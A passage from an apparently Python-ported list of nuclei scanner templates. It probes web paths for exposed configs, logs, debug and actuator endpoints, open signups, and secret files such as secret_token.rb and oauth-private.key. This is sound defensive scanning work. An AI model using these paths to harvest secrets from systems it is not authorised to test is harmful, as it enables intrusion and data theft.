        "description": 'Redis Configuration File - Detect (ported from nuclei template http/exposures/configs/redis-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['bind', 'protected-mode', 'port'], 'condition': 'or'}],
    },
    {
        "id": 'coolify-register-account', "name": 'Coolify Register User Account - Enabled',
        "severity": 'medium', "path": '/register',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Coolify Register User Account - Enabled (ported from nuclei template http/misconfiguration/coolify-register-account.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Password again', 'Coolify'], 'condition': 'or'}],
    },
    {
        "id": 'prisma-schema-exposure', "name": 'Exposed Prisma Database Schema - Exposure',
        "severity": 'medium', "path": '/schema.prisma',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Exposed Prisma Database Schema - Exposure (ported from nuclei template http/exposures/configs/prisma-schema-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['generator', 'datasource', 'provider =', 'model'], 'condition': 'or'}],
    },
    {
        "id": 'secret-token-rb', "name": 'Secret Token Ruby - File Disclosure',
        "severity": 'medium', "path": '/secret_token.rb',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Secret Token Ruby - File Disclosure (ported from nuclei template http/exposures/files/secret-token-rb.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['::Application.config.secret'], 'condition': 'or'}],
    },
    {
        "id": 'prometheus-promtail', "name": 'Prometheus Promtail - Exposure',
        "severity": 'medium', "path": '/service-discovery',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Prometheus Promtail - Exposure (ported from nuclei template http/misconfiguration/prometheus-promtail.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['>Promtail</a>', 'https://github.com/grafana/loki'], 'condition': 'or'}],
    },
    {
        "id": 'teslamate-unauth-access', "name": 'TeslaMate - Unauthenticated Access',
        "severity": 'medium', "path": '/settings',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'TeslaMate - Unauthenticated Access (ported from nuclei template http/misconfiguration/teslamate-unauth-access.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Settings · TeslaMate', 'URLs</h2>'], 'condition': 'or'}],
    },
    {
        "id": 'generic-php-files', "name": 'Generic PHP Backup Information Disclosure',
        "severity": 'medium', "path": '/settings.php.bak',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Generic PHP Backup Information Disclosure (ported from nuclei template http/exposures/backups/generic-php-files.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['DB_NAME'], 'condition': 'or'}],
    },
    {
        "id": 'untangle-admin-setup', "name": 'Untangle Exposed Admin Signup',
        "severity": 'medium', "path": '/setup/setup.do',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Untangle Exposed Admin Signup (ported from nuclei template http/misconfiguration/untangle-admin-setup.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>Setup Wizard</title>', 'java.untangle.com'], 'condition': 'or'}],
    },
    {
        "id": 'jenkins-openuser-register', "name": 'Jenkins Open User registration',
        "severity": 'medium', "path": '/signup',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Jenkins Open User registration (ported from nuclei template http/misconfiguration/jenkins/jenkins-openuser-register.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Create an account! [Jenkins]', 'Register [Jenkins]', 'Register - Jenkins'], 'condition': 'or'}],
    },
    {
        "id": 'slurm-hpc-dashboard', "name": 'Slurm HPC Dashboard - Detect',
        "severity": 'medium', "path": '/slurm/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Slurm HPC Dashboard - Detect (ported from nuclei template http/misconfiguration/slurm-hpc-dashboard.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>Slurm HPC Dashboard</title>', 'content="Slurm HPC dashboard'], 'condition': 'or'}],
    },
    {
        "id": 'sensitive-storage-data-expose', "name": 'Sensitive Storage Data - Detect',
        "severity": 'medium', "path": '/storage/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Sensitive Storage Data - Detect (ported from nuclei template http/exposures/files/sensitive-storage-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Index of', 'oauth-private.key'], 'condition': 'or'}],
    },
    {
        "id": 'craftcms-log-disclosure', "name": 'Craft CMS - Log File Disclosure',
        "severity": 'medium', "path": '/storage/logs/web.log',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Craft CMS - Log File Disclosure (ported from nuclei template http/exposures/logs/craftcms-log-disclosure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['craft_cms', 'UrlManager', 'schemaVersion'], 'condition': 'or'}],
    },
    {
        "id": 'opencart-error-log', "name": 'OpenCart Error Log Disclosure',
        "severity": 'medium', "path": '/system/storage/logs/error.log',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'OpenCart Error Log Disclosure (ported from nuclei template http/exposures/logs/opencart-error-log.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['PHP Notice', 'PHP Warning', 'PHP Error', 'PHP Fatal error', 'opencart', 'catalog/controller', 'catalog/model', 'system/library'], 'condition': 'or'}],
    },
    {
        "id": 'tcpconfig', "name": 'Rockwell Automation TCP/IP Configuration Information - Detect',
        "severity": 'medium', "path": '/tcpconfig.html',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Rockwell Automation TCP/IP Configuration Information - Detect (ported from nuclei template http/misconfiguration/tcpconfig.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['TCP/IP Configuration'], 'condition': 'or'}],
    },
    {
        "id": 'laravel-telescope', "name": 'Laravel Telescope Disclosure',
        "severity": 'medium', "path": '/telescope/requests',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Laravel Telescope Disclosure (ported from nuclei template http/exposures/logs/laravel-telescope.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>Telescope</title>', 'Requests', 'Commands', 'Schedule'], 'condition': 'or'}],
    },
    {
        "id": 'perfsonar-toolkit', "name": 'perfSONAR Toolkit - Exposure',
        "severity": 'medium', "path": '/toolkit/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'perfSONAR Toolkit - Exposure (ported from nuclei template http/misconfiguration/perfsonar-toolkit.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>perfSONAR Toolkit</title>'], 'condition': 'or'}],
    },
    {
        "id": 'transmission-dashboard', "name": 'Transmission Dashboard - Detect',
        "severity": 'medium', "path": '/transmission/web/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Transmission Dashboard - Detect (ported from nuclei template http/misconfiguration/transmission-dashboard.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['The Transmission Project', 'Transmission Web Interface', 'Transmission'], 'condition': 'or'}],
    },
    {
        "id": 'exposed-nomad', "name": 'Nomad - Exposed Jobs',
        "severity": 'medium', "path": '/ui/jobs',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Nomad - Exposed Jobs (ported from nuclei template http/misconfiguration/nomad-jobs.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Nomad', 'nomad-ui'], 'condition': 'or'}],
    },
    {
        "id": 'php-user-ini-disclosure', "name": 'Php User.ini Disclosure',
        "severity": 'medium', "path": '/user.ini',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Php User.ini Disclosure (ported from nuclei template http/exposures/files/php-user-ini-disclosure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['assert', 'highlight', 'opcache', 'mssql', 'oci8', 'agent'], 'condition': 'or'}],
    },
    {
        "id": 'docker-registry', "name": 'Docker Registry Listing',
        "severity": 'medium', "path": '/v2/_catalog',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Docker Registry Listing (ported from nuclei template http/misconfiguration/docker-registry.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"repositories":'], 'condition': 'or'}],
    },
    {
        "id": 'imprivata-installer', "name": 'Imprivata Appliance Installation Exposure',
        "severity": 'medium', "path": '/wizard/base.php',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Imprivata Appliance Installation Exposure (ported from nuclei template http/misconfiguration/installer/imprivata-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>Appliance Setup Wizard', 'Imprivata'], 'condition': 'or'}],
    },
    {
        "id": 'nextgen-gallery-pro-error-log', "name": 'WordPress NextGEN Gallery Pro - Error Log Disclosure',
        "severity": 'medium', "path": '/wp-content/debug.log',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'WordPress NextGEN Gallery Pro - Error Log Disclosure (ported from nuclei template http/misconfiguration/wordpress/nextgen-gallery-pro-error-log.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['nextgen'], 'condition': 'or'}],
    },
    {
        "id": 'wordfence-config-disclosure', "name": 'WordPress Wordfence - Configuration File Disclosure',
        "severity": 'medium', "path": '/wp-content/wflogs/config.php',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'WordPress Wordfence - Configuration File Disclosure (ported from nuclei template http/misconfiguration/wordpress/wordfence-config-disclosure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['plugins/wordfence', 'authKey"'], 'condition': 'or'}],
    },
    {
        "id": 'wordfence-rules-disclosure', "name": 'WordPress Wordfence - Rules File Disclosure',
        "severity": 'medium', "path": '/wp-content/wflogs/rules.php',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'WordPress Wordfence - Rules File Disclosure (ported from nuclei template http/misconfiguration/wordpress/wordfence-rules-disclosure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['wfWAFrule'], 'condition': 'or'}],
    },
    {
        "id": 'hp-ilo-serial-key-disclosure', "name": 'HP iLO Serial Key - Detect',
        "severity": 'medium', "path": '/xmldata?item=CpqKey',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'HP iLO Serial Key - Detect (ported from nuclei template http/exposures/configs/hp-ilo-serial-key-disclosure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['LTYPE', 'LNAME'], 'condition': 'or'}],
    },
    {
        "id": 'xprober-service', "name": 'X Prober Server - Information Disclosure',
        "severity": 'medium', "path": '/xprober.php',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'X Prober Server - Information Disclosure (ported from nuclei template http/exposures/configs/xprober-service.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"appName":"X Prober"', '<title>X Prober'], 'condition': 'or'}],
    },
    {
        "id": 'zabbix-dashboards-access', "name": 'zabbix-dashboards-access',
        "severity": 'medium', "path": '/zabbix/zabbix.php?action=dashboard.list',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'zabbix-dashboards-access (ported from nuclei template http/misconfiguration/zabbix-dashboards-access.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Create dashboard', 'Zabbix SIA'], 'condition': 'or'}],
    },
    {
        "id": 'editor-exposure', "name": 'Editor Configuration File - Detect',
        "severity": 'low', "path": '/.editorconfig',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Editor Configuration File - Detect (ported from nuclei template http/exposures/configs/editor-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['= true', 'indent_style'], 'condition': 'or'}],
    },
    {
        "id": 'firebase-detect', "name": 'firebase detect',
        "severity": 'low', "path": '/.settings/rules.json?auth=FIREBASE_SECRET',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'firebase detect (ported from nuclei template http/technologies/google/firebase-detect.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Could not parse auth token'], 'condition': 'or'}],
    },
    {
        "id": 'wordpress-wp-env-exposure', "name": 'WordPress Configuration wp-env - Exposure',
        "severity": 'low', "path": '/.wp-env.json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'WordPress Configuration wp-env - Exposure (ported from nuclei template http/exposures/configs/wordpress-wp-env-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"phpVersion"', '"plugins"', '"themes"'], 'condition': 'or'}],
    },
    {
        "id": 'exposed-bitkeeper', "name": 'BitKeeper Configuration - Detect',
        "severity": 'low', "path": '/BitKeeper/etc/config',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'BitKeeper Configuration - Detect (ported from nuclei template http/exposures/configs/exposed-bitkeeper.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['BitKeeper configuration', 'logging', 'description'], 'condition': 'or'}],
    },
    {
        "id": '3cx-config', "name": '3CX Config - File Disclosure',
        "severity": 'low', "path": '/SetupConfig.xml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": '3CX Config - File Disclosure (ported from nuclei template http/exposures/configs/3cx-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<SetupConfig'], 'condition': 'or'}],
    },
    {
        "id": 'elasticsearch-detect', "name": 'ElasticSearch Information Disclosure',
        "severity": 'low', "path": '/_cluster/health?pretty',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'ElasticSearch Information Disclosure (ported from nuclei template http/misconfiguration/elasticsearch.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"took":', '"number" :', '"number_of_nodes"', 'application/vnd.api+json'], 'condition': 'or'}],
    },
    {
        "id": 'ms-front-page-misconfig', "name": 'Microsoft FrontPage Configuration - Exposure',
        "severity": 'low', "path": '/_vti_inf.html',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Microsoft FrontPage Configuration - Exposure (ported from nuclei template http/misconfiguration/microsoft/ms-front-page-misconfig.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['vti_extenderversion:', 'FPVersion=', 'PasswordDir:', 'Catalog for database:'], 'condition': 'or'}],
    },
    {
        "id": 'airflow-debug', "name": 'Airflow Debug Trace',
        "severity": 'low', "path": '/admin/airflow/login',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Airflow Debug Trace (ported from nuclei template http/misconfiguration/airflow/airflow-debug.yaml)',
        "matchers": [{'type': 'status', 'status': [200, 500]}, {'type': 'word', 'part': 'all', 'words': ['<h1> Ooops. </h1>', 'Traceback (most recent call last)'], 'condition': 'or'}],
    },
    {
        "id": 'keycloak-admin-console-config', "name": 'Keycloak Admin Console Configuration Disclosure',
        "severity": 'low', "path": '/admin/master/console/config',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Keycloak Admin Console Configuration Disclosure (ported from nuclei template http/exposures/configs/keycloak-admin-console-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"realm":', '"resource":', '"auth-server-url":'], 'condition': 'or'}],
    },
    {
        "id": 'joomla-fpd', "name": 'Joomla! - Full Path Disclosure',
        "severity": 'low', "path": '/administrator/manifests/files/joomla.xml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Joomla! - Full Path Disclosure (ported from nuclei template http/misconfiguration/joomla-fpd.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<version>', '<creationDate>', '</metafile>'], 'condition': 'or'}],
    },
    {
        "id": 'sonarqube-public-projects', "name": 'Sonarqube with public projects',
        "severity": 'low', "path": '/api/components/suggestions?recentlyBrowsed=',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Sonarqube with public projects (ported from nuclei template http/misconfiguration/sonarqube-public-projects.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"results":', '"items":', '"more":'], 'condition': 'or'}],
    },
    {
        "id": 'librechat-config-exposure', "name": 'librechat - Config Exposure',
        "severity": 'low', "path": '/api/config',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'librechat - Config Exposure (ported from nuclei template http/exposures/configs/librechat-config-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['LibreChat', 'serverDomain', 'registrationEnabled', 'passwordResetEnabled'], 'condition': 'or'}],
    },
    {
        "id": 'jfrog-artifactory-exposure', "name": 'JFrog Artifactory Artifacts Exposure',
        "severity": 'low', "path": '/artifactory/api/repositories',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'JFrog Artifactory Artifacts Exposure (ported from nuclei template http/misconfiguration/jfrog-artifactory-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"key" :', '"type" :', '"url" :', '"packageType" :', 'application/vnd.org.jfrog.artifactory'], 'condition': 'or'}],
    },
    {
        "id": 'springboot-autoconfig', "name": 'Detect Springboot autoconfig Actuator',
        "severity": 'low', "path": '/autoconfig',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Detect Springboot autoconfig Actuator (ported from nuclei template http/misconfiguration/springboot/springboot-autoconfig.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['positiveMatches', 'AuditAutoConfiguration#auditListener', 'EndpointAutoConfiguration#beansEndpoint'], 'condition': 'or'}],
    },
    {
        "id": 'springboot-beans', "name": 'Detect Springboot Beans Actuator',
        "severity": 'low', "path": '/beans',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Detect Springboot Beans Actuator (ported from nuclei template http/misconfiguration/springboot/springboot-beans.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"type"', '"beans"', '"dependencies"', '"scope"', 'application/vnd.spring-boot.actuator', 'application/vnd.spring-boot.actuator.v1+json'], 'condition': 'or'}],
    },
    {
        "id": 'springboot-caches', "name": 'Springboot Actuator Caches',
        "severity": 'low', "path": '/caches',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Springboot Actuator Caches (ported from nuclei template http/misconfiguration/springboot/springboot-caches.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['cacheManagers', 'application/vnd.spring-boot.actuator', 'application/vnd.spring-boot.actuator.v1+json', 'application/vnd.spring-boot.actuator.v2+json'], 'condition': 'or'}],
    },
    {
        "id": 'codeception-config', "name": 'Codeception YAML Configuration File - Detect',
        "severity": 'low', "path": '/codeception.yml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Codeception YAML Configuration File - Detect (ported from nuclei template http/exposures/configs/codeception-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['paths:', 'settings:'], 'condition': 'or'}],
    },
    {
        "id": 'springboot-conditions', "name": 'Detect Springboot Conditions Actuator',
        "severity": 'low', "path": '/conditions',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Detect Springboot Conditions Actuator (ported from nuclei template http/misconfiguration/springboot/springboot-conditions.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"positiveMatches":{', '"unconditionalClasses":[', 'application/vnd.spring-boot.actuator', 'application/vnd.spring-boot.actuator.v1+json'], 'condition': 'or'}],
    },
    {
        "id": 'springboot-configprops', "name": 'Detect Springboot Configprops Actuator',
        "severity": 'low', "path": '/configprops',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Detect Springboot Configprops Actuator (ported from nuclei template http/misconfiguration/springboot/springboot-configprops.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['org.springframework.boot.actuate', 'beans', 'context', 'application/vnd.spring-boot.actuator', 'application/vnd.spring-boot.actuator.v1+json'], 'condition': 'or'}],
    },
    {
        "id": 'joomla-config-dist-file', "name": 'Joomla! Configuration File - Detect',
        "severity": 'low', "path": '/configuration.php-dist',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Joomla! Configuration File - Detect (ported from nuclei template http/exposures/configs/joomla-config-dist-file.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Joomla', 'JConfig', '@package'], 'condition': 'or'}],
    },
    {
        "id": 'yii-debugger', "name": 'View Yii Debugger Information',
        "severity": 'low', "path": '/debug/default/view.html',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'View Yii Debugger Information (ported from nuclei template http/exposures/configs/yii-debugger.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>Yii Debugger</title>', 'Route', 'Time', 'Memory'], 'condition': 'or'}],
    },
    {
        "id": 'go-pprof-debug', "name": 'Go pprof Debug Page',
        "severity": 'low', "path": '/debug/pprof/heap?debug=1',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Go pprof Debug Page (ported from nuclei template http/exposures/logs/go-pprof-debug.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['heap profile:', 'Alloc'], 'condition': 'or'}],
    },
    {
        "id": 'debug-vars', "name": 'Golang Expvar - Detect',
        "severity": 'low', "path": '/debug/vars',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Golang Expvar - Detect (ported from nuclei template http/exposures/configs/debug-vars.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"memstats":', '"cmdline":'], 'condition': 'or'}],
    },
    {
        "id": 'domcfg-page', "name": 'Lotus Domino Configuration Page',
        "severity": 'low', "path": '/domcfg.nsf',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Lotus Domino Configuration Page (ported from nuclei template http/exposures/files/domcfg-page.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Web Server Configuration', 'Mapping', 'Mappings'], 'condition': 'or'}],
    },
    {
        "id": 'springboot-dump', "name": 'Detect Springboot Dump Actuator',
        "severity": 'low', "path": '/dump',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Detect Springboot Dump Actuator (ported from nuclei template http/misconfiguration/springboot/springboot-dump.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['threadName', 'threadId', 'waitedTime', 'lockName', 'stackTrace', 'methodName'], 'condition': 'or'}],
    },
    {
        "id": 'springboot-env', "name": 'Springboot Env Actuator - Detect',
        "severity": 'low', "path": '/env',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Springboot Env Actuator - Detect (ported from nuclei template http/misconfiguration/springboot/springboot-env.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['applicationConfig', 'activeProfiles', 'server.port', 'local.server.port', 'application/vnd.spring-boot.actuator', 'application/vnd.spring-boot.actuator.v1+json', 'application/vnd.spring-boot.actuator.v2+json', 'application/vnd.spring-boot.actuator.v3+json'], 'condition': 'or'}],
    },
    {
        "id": 'javascript-env', "name": 'JavaScript Environment Configuration - Detect',
        "severity": 'low', "path": '/env.js',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'JavaScript Environment Configuration - Detect (ported from nuclei template http/exposures/files/javascript-env.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['module.exports', 'const audience', 'const domain', 'NODE_ENV', 'LOG_LEVEL', 'TOKEN', 'window.__ENV =', 'Bootstrap'], 'condition': 'or'}],
    },
    {
        "id": 'tomcat-cookie-exposed', "name": 'Tomcat Cookie Exposed',
        "severity": 'low', "path": '/examples/servlets/servlet/CookieExample',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Tomcat Cookie Exposed (ported from nuclei template http/misconfiguration/tomcat-cookie-exposed.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Cookies Example', 'Your browser is sending the following cookies:'], 'condition': 'or'}],
    },
    {
        "id": 'springboot-features', "name": 'Detects Springboot Features Actuator',
        "severity": 'low', "path": '/features',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Detects Springboot Features Actuator (ported from nuclei template http/misconfiguration/springboot/springboot-features.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"enabled":[', '"disabled":[', 'application/vnd.spring-boot.actuator', 'application/vnd.spring-boot.actuator.v1+json'], 'condition': 'or'}],
    },
    {
        "id": 'firebase-debug-log', "name": 'Firebase Debug Log File Exposure',
        "severity": 'low', "path": '/firebase-debug.log',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Firebase Debug Log File Exposure (ported from nuclei template http/exposures/logs/firebase-debug-log.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['[debug]', 'firebase', 'googleapis.com'], 'condition': 'or'}],
    },
    {
        "id": 'springboot-flyway', "name": 'Springboot Flyway API',
        "severity": 'low', "path": '/flyway',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Springboot Flyway API (ported from nuclei template http/misconfiguration/springboot/springboot-flyway.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['flywayBeans', 'application/vnd.spring-boot.actuator', 'application/vnd.spring-boot.actuator.v1+json', 'application/vnd.spring-boot.actuator.v2+json'], 'condition': 'or'}],
    },
    {
        "id": 'springboot-httpexchanges', "name": 'Detects Springboot HTTP Exchanges Actuator',
        "severity": 'low', "path": '/httpexchanges',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Detects Springboot HTTP Exchanges Actuator (ported from nuclei template http/misconfiguration/springboot/springboot-httpexchanges.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"exchanges"', '"request"', '"response"', 'application/vnd.spring-boot.actuator', 'application/vnd.spring-boot.actuator.v3+json'], 'condition': 'or'}],
    },
    {
        "id": 'springboot-httptrace', "name": 'Detect Springboot httptrace',
        "severity": 'low', "path": '/httptrace',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Detect Springboot httptrace (ported from nuclei template http/misconfiguration/springboot/springboot-httptrace.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"traces"', '"timestamp"', '"principal"', '"session"', 'application/vnd.spring-boot.actuator', 'application/vnd.spring-boot.actuator.v1+json'], 'condition': 'or'}],
    },
    {
        "id": 'openstack-config', "name": 'Openstack - Infomation Disclosure',
        "severity": 'low', "path": '/info',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Openstack - Infomation Disclosure (ported from nuclei template http/misconfiguration/openstack-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['{"formpost"', '"bulk_'], 'condition': 'or'}],
    },
    {
        "id": 'springboot-integrationgraph', "name": 'Springboot Actuator integrationgraph',
        "severity": 'low', "path": '/integrationgraph',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Springboot Actuator integrationgraph (ported from nuclei template http/misconfiguration/springboot/springboot-integrationgraph.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['provider', 'integrationPatternType', 'application/vnd.spring-boot.actuator', 'application/vnd.spring-boot.actuator.v1+json', 'application/vnd.spring-boot.actuator.v2+json', 'application/vnd.spring-boot.actuator.v3+json'], 'condition': 'or'}],
    },
    {
        "id": 'springboot-jolokia', "name": 'Detects Springboot Jolokia Actuator',
        "severity": 'low', "path": '/jolokia',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Detects Springboot Jolokia Actuator (ported from nuclei template http/misconfiguration/springboot/springboot-jolokia.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"config":{', '"agentId":"', 'application/vnd.spring-boot.actuator', 'application/vnd.spring-boot.actuator.v1+json', 'application/vnd.spring-boot.actuator.v2+json', 'application/vnd.spring-boot.actuator.v3+json'], 'condition': 'or'}],
    },
    {
        "id": 'springboot-liquidbase', "name": 'Springboot Liquidbase API',
        "severity": 'low', "path": '/liquibase',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Springboot Liquidbase API (ported from nuclei template http/misconfiguration/springboot/springboot-liquidbase.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['liquibase', '"FILENAME":"', 'application/vnd.spring-boot.actuator', 'application/vnd.spring-boot.actuator.v1+json', 'application/vnd.spring-boot.actuator.v2+json'], 'condition': 'or'}],
    },
    {
